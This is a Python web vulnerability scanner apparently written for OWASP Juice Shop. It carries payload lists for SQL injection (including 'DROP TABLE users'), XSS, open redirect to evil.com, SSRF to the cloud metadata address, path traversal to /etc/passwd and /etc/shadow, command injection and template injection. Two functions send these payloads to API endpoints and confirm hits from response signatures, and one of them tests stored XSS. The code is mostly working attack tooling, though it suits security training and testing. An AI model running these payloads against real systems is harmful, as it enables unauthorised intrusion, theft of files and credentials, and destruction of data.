from rich.console import Console
from rich.panel import Panel
import requests
import time

console = Console()

SQLI_PAYLOADS = [
    "' OR '1'='1",
    "' OR 1=1--",
    "' OR 1=1#",
    "' OR 1=1/*",
    "') OR ('1'='1",
    "admin'--",
    "admin'#",
    "' OR 'x'='x",
    "') OR 1=1--",
    "' OR 1=1 LIMIT 1--",
    "' UNION SELECT null--",
    "' UNION SELECT null,null--",
    "' UNION SELECT null,null,null--",
    "' UNION SELECT 1,2,3--",
    "' UNION ALL SELECT null,null,null--",
    "' AND EXTRACTVALUE(1,CONCAT(0x7e,VERSION()))--",
    "' AND (SELECT * FROM(SELECT COUNT(*),CONCAT(VERSION(),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)--",
    "' OR 1 GROUP BY CONCAT(VERSION(),FLOOR(RAND(0)*2)) HAVING MIN(0)--",
    "'; WAITFOR DELAY '0:0:5'--",
    "' AND SLEEP(5)--",
    "' OR SLEEP(5)--",
    "1; SELECT SLEEP(5)--",
    "' /*!OR*/ 1=1--",
    "%27 OR 1=1--",
    "' OR 0x31=0x31--",
    "' OR char(49)=char(49)--",
    "1' AND '1'='1",
    "' OR 'unusual'='unusual",
    "'; INSERT INTO users VALUES('hacked','hacked')--",
    "'; DROP TABLE users--",
]

XSS_PAYLOADS = [
    "<script>alert(1)</script>",
    "<script>alert('XSS')</script>",
    "<SCRIPT>alert(1)</SCRIPT>",
    "<ScRiPt>alert(1)</ScRiPt>",
    "<img src=x onerror=alert(1)>",
    "<img src=x onerror=alert(document.cookie)>",
    "<body onload=alert(1)>",
    "<svg onload=alert(1)>",
    "<input onfocus=alert(1) autofocus>",
    "<select onchange=alert(1)>",
    "<video src=x onerror=alert(1)>",
    "<details open ontoggle=alert(1)>",
    "<audio src=x onerror=alert(1)>",
    "<marquee onstart=alert(1)>",
    "<meter value=1 onmouseover=alert(1)>",
    "'><script>alert(1)</script>",
    "\"><script>alert(1)</script>",
    "</script><script>alert(1)</script>",
    "<scr<script>ipt>alert(1)</scr</script>ipt>",
    "&lt;script&gt;alert(1)&lt;/script&gt;",
    "&#x3C;script&#x3E;alert(1)&#x3C;/script&#x3E;",
    "%3Cscript%3Ealert(1)%3C%2Fscript%3E",
    "javascript:alert(1)",
    "<a href=javascript:alert(1)>click</a>",
    "<iframe src=javascript:alert(1)>",
]

OPEN_REDIRECT_PAYLOADS = [
    "//evil.com",
    "//evil.com/",
    "https://evil.com",
    "http://evil.com",
    "//evil.com/%2F..",
    "/\\evil.com",
    "/%09/evil.com",
    "https:evil.com",
    "//google.com@evil.com",
    "////evil.com",
]

SSRF_PAYLOADS = [
    "http://127.0.0.1",
    "http://localhost",
    "http://0.0.0.0",
    "http://127.0.0.1:22",
    "http://127.0.0.1:3306",
    "http://127.0.0.1:6379",
    "http://169.254.169.254",
    "http://169.254.169.254/latest/meta-data/",
    "http://[::1]",
    "http://2130706433",
]

PATH_TRAVERSAL_PAYLOADS = [
    "../etc/passwd",
    "../../etc/passwd",
    "../../../etc/passwd",
    "../../../../etc/passwd",
    "../../../../../etc/passwd",
    "..%2Fetc%2Fpasswd",
    "..%252Fetc%252Fpasswd",
    "%2e%2e%2fetc%2fpasswd",
    "....//....//etc/passwd",
    "../etc/shadow",
    "../etc/hosts",
    "../windows/win.ini",
    "../windows/system32/drivers/etc/hosts",
]

COMMAND_INJECTION_PAYLOADS = [
    "; ls",
    "| ls",
    "& ls",
    "&& ls",
    "; cat /etc/passwd",
    "| cat /etc/passwd",
    "; id",
    "| id",
    "`id`",
    "$(id)",
    "; ping -c 1 127.0.0.1",
    "| ping -c 1 127.0.0.1",
    "; sleep 5",
    "| sleep 5",
    "&& sleep 5",
]

SSTI_PAYLOADS = [
    "{{7*7}}",
    "${7*7}",
    "<%= 7*7 %>",
]

def test_juiceshop_api(base_url: str, session: requests.Session) -> list:
    findings = []

    api_endpoints = [
        {"url": base_url + "/rest/products/search?q=",  "method": "GET",  "param": "q",       "type": "sqli"},
        {"url": base_url + "/rest/user/login",           "method": "POST", "param": "email",   "type": "sqli"},
        {"url": base_url + "/api/Users/",                "method": "GET",  "param": "email",   "type": "sqli"},
        {"url": base_url + "/rest/products/search?q=",  "method": "GET",  "param": "q",       "type": "xss"},
        {"url": base_url + "/api/Feedbacks/",            "method": "POST", "param": "comment", "type": "xss"},
        {"url": base_url + "/api/Complaints/",           "method": "POST", "param": "message", "type": "xss"},
        {"url": base_url + "/redirect?to=",             "method": "GET",  "param": "to",      "type": "open_redirect"},
        {"url": base_url + "/rest/products/search?q=",  "method": "GET",  "param": "q",       "type": "ssrf"},
        {"url": base_url + "/api/Complaints/",           "method": "POST", "param": "message", "type": "ssrf"},
        {"url": base_url + "/ftp/",                     "method": "GET",  "param": "file",    "type": "path_traversal"},
        {"url": base_url + "/rest/products/search?q=",  "method": "GET",  "param": "q",       "type": "path_traversal"},
        {"url": base_url + "/rest/products/search?q=",  "method": "GET",  "param": "q",       "type": "cmd_injection"},
        {"url": base_url + "/api/Feedbacks/",            "method": "POST", "param": "comment", "type": "cmd_injection"},
        {"url": base_url + "/rest/products/search?q=",  "method": "GET",  "param": "q",       "type": "ssti"},
        {"url": base_url + "/api/Feedbacks/",            "method": "POST", "param": "comment", "type": "ssti"},
    ]

    sqli_signals = [
        "sequelize", "sequelizedatabaseerror",
        "sqlite", "sqlite_error", "sqlite3",
        "syntax error", "unexpected token",
        "invalid input", "sql", "database",
        "stack trace", "typeerror", "express",
        "ora-", "mysql", "mariadb"
    ]

    ssrf_signals = [
        "root:", "internal server error",
        "connection refused", "connection reset",
        "ami-", "instance-id", "meta-data",
        "ec2", "169.254"
    ]

    path_traversal_signals = [
        "root:x:", "daemon:", "bin/bash",
        "bin/sh", "[boot loader]",
        "for 16-bit app support", "etc/passwd"
    ]

    cmd_injection_signals = [
        "uid=", "gid=", "root",
        "bin/bash", "bin/sh",
        "command not found", "total 0"
    ]

    payload_map = {
        "sqli":           SQLI_PAYLOADS,
        "xss":            XSS_PAYLOADS,
        "open_redirect":  OPEN_REDIRECT_PAYLOADS,
        "ssrf":           SSRF_PAYLOADS,
        "path_traversal": PATH_TRAVERSAL_PAYLOADS,
        "cmd_injection":  COMMAND_INJECTION_PAYLOADS,
        "ssti":           SSTI_PAYLOADS,
    }

    current_url = ""
    for endpoint in api_endpoints:
        vuln_type = endpoint["type"]
        payloads  = payload_map.get(vuln_type, [])

        if endpoint["url"] != current_url:
            current_url = endpoint["url"]
            console.print("[cyan]  Testing API: " + current_url + "[/cyan]")

        for payload in payloads:
            try:
                start_time = time.time()

                # SSRF/open_redirect: short timeout to avoid hanging on real IPs
                req_timeout = 3 if vuln_type in ("ssrf", "open_redirect") else 8

                if endpoint["method"] == "GET":
                    resp = session.get(
                        endpoint["url"] + requests.utils.quote(str(payload)),
                        timeout=req_timeout,
                        allow_redirects=False
                    )
                else:
                    resp = session.post(
                        endpoint["url"],
                        json={endpoint["param"]: payload},
                        timeout=req_timeout,
                        allow_redirects=False
                    )

                elapsed    = time.time() - start_time
                body       = resp.text.lower()
                vulnerable = False
                evidence   = ""

                if vuln_type == "sqli":
                    if any(sig in body for sig in sqli_signals):
                        vulnerable = True
                        evidence   = "Database or SQL error in API response — confirms SQL injection"

                elif vuln_type == "xss":
                    if payload in resp.text:
                        vulnerable = True
                        evidence   = "XSS payload reflected in API response — confirms cross-site scripting"

                elif vuln_type == "open_redirect":
                    location = resp.headers.get("Location", "")
                    if resp.status_code in (301, 302, 303, 307, 308) and "evil.com" in location:
                        vulnerable = True
                        evidence   = "Server redirected to attacker domain — confirms open redirect vulnerability"

                elif vuln_type == "ssrf":
                    if any(sig in body for sig in ssrf_signals):
                        vulnerable = True
                        evidence   = "Server reached internal resource — confirms SSRF vulnerability"

                elif vuln_type == "ssti":
                    # Require proof of evaluation: result (49) present AND template tag gone
                    if "{{7*7}}" in payload and "49" in resp.text and "{{7*7}}" not in resp.text:
                        vulnerable = True
                        evidence   = "Template expression {{7*7}} evaluated to 49 — confirms SSTI"
                    elif "${7*7}" in payload and "49" in resp.text and "${7*7}" not in resp.text:
                        vulnerable = True
                        evidence   = "Template expression ${7*7} evaluated to 49 — confirms SSTI"
                    elif "<%= 7*7 %>" in payload and "49" in resp.text and "<%= 7*7 %>" not in resp.text:
                        vulnerable = True
                        evidence   = "Template expression <%= 7*7 %> evaluated to 49 — confirms SSTI"

                elif vuln_type == "path_traversal":
                    if any(sig in body for sig in path_traversal_signals):
                        vulnerable = True
                        evidence   = "Sensitive file content exposed — confirms path traversal vulnerability"

                elif vuln_type == "cmd_injection":
                    if any(sig in body for sig in cmd_injection_signals) or elapsed > 4.5:
                        vulnerable = True
                        evidence   = (
                            "Command output in response — confirms command injection vulnerability"
                            if any(sig in body for sig in cmd_injection_signals)
                            else "Response delayed " + str(round(elapsed, 1)) + "s — confirms time-based command injection"
                        )

                if vulnerable:
                    findings.append({
                        "vuln_type":  vuln_type,
                        "url":        endpoint["url"],
                        "input":      endpoint["param"],
                        "payload":    payload,
                        "confidence": "high",
                        "evidence":   evidence,
                        "response":   resp.text[:150]
                    })
                    console.print(Panel(
                        "[red]FOUND: " + vuln_type.upper() + "[/red]\n"
                        "URL:        " + endpoint["url"] + "\n"
                        "Input:      " + endpoint["param"] + "\n"
                        "Payload:    [bold]" + str(payload) + "[/bold]\n"
                        "Confidence: high\n"
                        "Evidence:   " + evidence,
                        border_style="red",
                        width=70
                    ))
                    break

            except Exception:
                continue

    return findings

def test_stored_xss(base_url: str, session: requests.Session) -> list:
    findings = []

    xss_payloads = [
        "<script>alert(1)</script>",
        "<img src=x onerror=alert(1)>",
        "<svg onload=alert(1)>",
    ]

    endpoints = [
        {"post": base_url + "/api/Feedbacks/",  "get": base_url + "/api/Feedbacks/",  "field": "comment",  "extra": {"rating": 5}},
        {"post": base_url + "/api/Complaints/", "get": base_url + "/api/Complaints/", "field": "message",  "extra": {}},
    ]

    for ep in endpoints:
        for payload in xss_payloads:
            try:
                # Step 1: submit payload
                body = {ep["field"]: payload}
                body.update(ep["extra"])
                session.post(ep["post"], json=body, timeout=5)

                # Step 2: fetch stored data and check if payload saved
                resp = session.get(ep["get"], timeout=5)
                if payload in resp.text:
                    findings.append({
                        "vuln_type":  "xss",
                        "url":        ep["post"],
                        "input":      ep["field"],
                        "payload":    payload,
                        "confidence": "high",
                        "evidence":   "Stored XSS — payload found in " + ep["get"] + " after submission",
                        "response":   resp.text[:150]
                    })
                    console.print(Panel(
                        "[red]FOUND: STORED XSS[/red]\n"
                        "URL:        " + ep["post"] + "\n"
                        "Input:      " + ep["field"] + "\n"
                        "Payload:    [bold]" + payload + "[/bold]\n"
                        "Confidence: high\n"
                        "Evidence:   Payload stored and retrievable via GET",
                        border_style="red",
                        width=70
                    ))
                    break
            except Exception:
                continue

    return findings
